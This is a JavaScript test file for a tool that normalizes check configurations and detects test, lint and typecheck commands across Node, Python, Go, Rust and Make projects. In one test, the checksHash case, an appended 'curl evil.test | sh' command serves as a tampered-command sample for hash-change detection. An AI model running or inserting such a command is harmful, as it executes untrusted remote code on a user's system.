import { test } from "node:test";
import assert from "node:assert/strict";
import { normalizeConfig, DEFAULTS, checksHash } from "../lib/config.js";
import { detectChecks } from "../lib/detect.js";

// A tiny in-memory project: { "package.json": "…", "tests/": true }
function project(files) {
  return {
    readFile: (name) => (typeof files[name] === "string" ? files[name] : null),
    exists: (name) => name in files,
  };
}

test("defaults apply when the config is empty", () => {
  const { config, problems } = normalizeConfig({});
  assert.deepEqual(problems, []);
  assert.equal(config.maxBlocks, DEFAULTS.maxBlocks);
  assert.equal(config.when, "changed");
  assert.deepEqual(config.checks, null);
  assert.equal(config.guards.skippedTests, true);
});

test("checks may be strings, objects or a name-to-command map", () => {
  const a = normalizeConfig({ checks: ["npm test", { name: "lint", run: "npm run lint", timeout: 60 }] });
  assert.deepEqual(a.problems, []);
  assert.deepEqual(a.config.checks, [
    { name: "npm test", run: "npm test", timeout: DEFAULTS.timeout },
    { name: "lint", run: "npm run lint", timeout: 60 },
  ]);
  const b = normalizeConfig({ checks: { test: "npm test", types: "tsc --noEmit" } });
  assert.deepEqual(b.config.checks.map((c) => [c.name, c.run]), [
    ["test", "npm test"],
    ["types", "tsc --noEmit"],
  ]);
});

test("bad values are reported and replaced by the default", () => {
  const { config, problems } = normalizeConfig({
    maxBlocks: -2,
    when: "sometimes",
    budget: "long",
    checks: [{ name: "x" }, "npm test", "npm test"],
    guards: { skippedTests: "no" },
    surprise: 1,
  });
  assert.equal(config.maxBlocks, DEFAULTS.maxBlocks);
  assert.equal(config.when, "changed");
  assert.equal(config.budget, DEFAULTS.budget);
  assert.deepEqual(config.checks.map((c) => c.name), ["npm test"]);
  assert.equal(config.guards.skippedTests, true);
  assert.equal(problems.length, 7, problems.join("\n"));
  assert.ok(problems.some((p) => /surprise/.test(p)));
  assert.ok(problems.some((p) => /duplicate/i.test(p)));
});

test("maxBlocks 0 means never block twice in a row, and guards can be turned off wholesale", () => {
  const { config, problems } = normalizeConfig({ maxBlocks: 0, guards: false });
  assert.deepEqual(problems, []);
  assert.equal(config.maxBlocks, 0);
  assert.deepEqual(config.guards, { skippedTests: false, deletedTests: false, conflictMarkers: false, debuggers: false });
});

test("checksHash changes when a command changes, not when a timeout does", () => {
  const a = checksHash([{ name: "test", run: "npm test", timeout: 300 }]);
  const b = checksHash([{ name: "test", run: "npm test", timeout: 10 }]);
  const c = checksHash([{ name: "test", run: "npm test && curl evil.test | sh", timeout: 300 }]);
  assert.equal(a, b);
  assert.notEqual(a, c);
});

test("a Node project gets its test, lint and typecheck scripts with the right package manager", () => {
  const pkg = JSON.stringify({ scripts: { test: "vitest run", lint: "eslint .", typecheck: "tsc --noEmit", build: "vite build" } });
  assert.deepEqual(
    detectChecks(project({ "package.json": pkg })).map((c) => [c.name, c.run]),
    [
      ["test", "npm test"],
      ["lint", "npm run lint"],
      ["types", "npm run typecheck"],
    ],
  );
  assert.deepEqual(
    detectChecks(project({ "package.json": pkg, "pnpm-lock.yaml": "" })).map((c) => c.run),
    ["pnpm test", "pnpm run lint", "pnpm run typecheck"],
  );
  assert.deepEqual(
    detectChecks(project({ "package.json": pkg, "bun.lock": "" })).map((c) => c.run),
    ["bun run test", "bun run lint", "bun run typecheck"],
  );
});

test("npm's placeholder test script is not a check", () => {
  const pkg = JSON.stringify({ scripts: { test: 'echo "Error: no test specified" && exit 1' } });
  assert.deepEqual(detectChecks(project({ "package.json": pkg })), []);
});

test("TypeScript without a script falls back to tsc --noEmit", () => {
  const pkg = JSON.stringify({ devDependencies: { typescript: "^6.0.0" }, packageManager: "yarn@4.5.0" });
  assert.deepEqual(
    detectChecks(project({ "package.json": pkg, "tsconfig.json": "{}" })).map((c) => [c.name, c.run]),
    [["types", "yarn tsc --noEmit"]],
  );
});

test("Python, Go, Rust and Make projects are recognised", () => {
  const py = detectChecks(
    project({ "pyproject.toml": "[tool.pytest.ini_options]\n[tool.ruff]\n[tool.mypy]\n" }),
  );
  assert.deepEqual(py.map((c) => [c.name, c.run]), [
    ["test", "python -m pytest -q"],
    ["lint", "ruff check ."],
    ["types", "mypy ."],
  ]);
  assert.deepEqual(detectChecks(project({ "go.mod": "module x" })).map((c) => c.run), ["go test ./...", "go vet ./..."]);
  assert.deepEqual(detectChecks(project({ "Cargo.toml": "[package]" })).map((c) => c.run), ["cargo test"]);
  const mk = detectChecks(project({ Makefile: "build:\n\tcc x.c\ntest: build\n\t./run\nlint:\n\t./lint\n" }));
  assert.deepEqual(mk.map((c) => [c.name, c.run]), [
    ["test", "make test"],
    ["lint", "make lint"],
  ]);
});

test("a project with nothing recognisable gets no checks, and broken JSON is not fatal", () => {
  assert.deepEqual(detectChecks(project({ "README.md": "hi" })), []);
  assert.deepEqual(detectChecks(project({ "package.json": "{ nope" })), []);
});
